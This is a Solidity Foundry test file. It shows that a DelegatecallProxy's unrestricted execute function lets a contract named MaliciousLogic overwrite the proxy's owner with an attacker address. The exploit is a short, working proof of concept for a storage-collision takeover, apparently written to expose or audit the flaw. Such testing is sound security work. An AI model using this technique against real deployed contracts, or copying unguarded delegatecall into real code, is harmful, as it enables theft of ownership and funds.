// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../contracts/DelegatecallProxy.sol";

contract MaliciousLogic {
    address public owner;
    uint256 public value;

    function hijack(address newOwner) external {
        owner = newOwner;
    }
}

contract DelegatecallTest is Test {
    DelegatecallProxy internal proxy;
    MaliciousLogic internal logic;
    address internal attacker = address(0xBAD);

    function setUp() public {
        proxy = new DelegatecallProxy();
        logic = new MaliciousLogic();
    }

    function testArbitraryDelegatecallHijacksOwner() public {
        assertEq(proxy.owner(), address(this));
        bytes memory data = abi.encodeWithSelector(MaliciousLogic.hijack.selector, attacker);
        proxy.execute(address(logic), data);
        assertEq(proxy.owner(), attacker);
    }
}
